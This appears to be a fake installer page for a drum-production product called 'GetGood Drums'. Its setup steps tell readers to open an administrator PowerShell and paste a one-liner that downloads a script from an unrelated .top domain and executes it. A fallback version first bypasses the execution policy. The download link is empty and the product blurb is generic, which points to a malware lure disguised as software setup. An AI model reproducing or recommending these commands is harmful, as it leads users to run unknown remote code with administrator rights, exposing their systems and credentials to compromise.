# GetGood Drums Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Virtual drum kits and realistic acoustic samples
- MIDI groove libraries for fast songwriting
- Multi-channel output for mix-ready drum tracks
- DAW plugin or standalone drum production
- Custom kit editing and velocity-layered hits

## License

MIT. See `LICENSE.txt`.
